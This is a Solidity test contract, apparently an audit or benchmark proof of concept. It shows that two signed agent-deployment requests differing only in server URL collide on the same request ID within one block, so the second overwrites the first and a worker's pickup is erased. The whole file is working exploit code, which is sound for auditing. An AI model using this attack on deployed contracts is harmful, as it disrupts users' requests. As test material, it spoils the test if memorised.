// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L07_r1 is ExhibitHarness {
    MockERC721 nft;
    uint256 constant TOKEN_ID = 7;
    string constant PROPOSAL = "eyJsYXRlbmN5Ijo1fQ";
    string constant URL1 = "https://worker1.crestal.network";
    string constant URL2 = "https://worker2.crestal.network";

    function setupEnv() private {
        // admin puts protocol into realistic state
        address signer = vm.addr(0xA11CE);
        blueprint.addWhitelistAddress(signer);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, TOKEN_ID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        setupEnv();

        // whitelisted signer signs two requests differing only in serverURL
        (bytes memory sig1, address signer) = generateSignature(projectId, PROPOSAL, URL1);
        bytes32 d2 = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, URL2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, d2);
        bytes memory sig2 = abi.encodePacked(r, s, v);

        address relayer = makeAddr("relayer");

        // relayer submits first signed request
        vm.startPrank(relayer);
        bytes32 rid1 =
            blueprint.createAgentWithWhitelistUsersWithSig(projectId, PROPOSAL, address(0), URL1, TOKEN_ID, sig1);
        vm.stopPrank();

        // worker legitimately picks up the first request
        vm.startPrank(workerAddress);
        bool picked = blueprint.submitDeploymentRequest(projectId, rid1);
        vm.stopPrank();
        assertTrue(picked, "worker pickup failed");
        (BlueprintCore.Status stBefore, address wBefore) = blueprint.requestDeploymentStatus(rid1);
        assertTrue(stBefore == BlueprintCore.Status.Pickup, "status not picked");
        assertEq(wBefore, workerAddress, "worker not recorded");

        // relayer submits second signed request: same projectId + proposal, different
        // serverURL, same block -> hardcoded index 0 should collide requestIDs
        vm.startPrank(relayer);
        bool ok;
        bytes32 rid2;
        try blueprint.createAgentWithWhitelistUsersWithSig(projectId, PROPOSAL, address(0), URL2, TOKEN_ID, sig2)
        returns (bytes32 x) {
            ok = true;
            rid2 = x;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        assertTrue(ok, "second signed request reverted: no requestID collision possible");
        assertEq(rid1, rid2, "requestIDs differ: index-0 collision does not occur");

        // collision overwrote the first request: worker's pickup erased, request lost
        (BlueprintCore.Status stAfter, address wAfter) = blueprint.requestDeploymentStatus(rid1);
        assertTrue(stAfter == BlueprintCore.Status.Issued, "first request status not reset");
        assertEq(wAfter, address(0), "worker pickup was not erased by overwrite");
    }
}
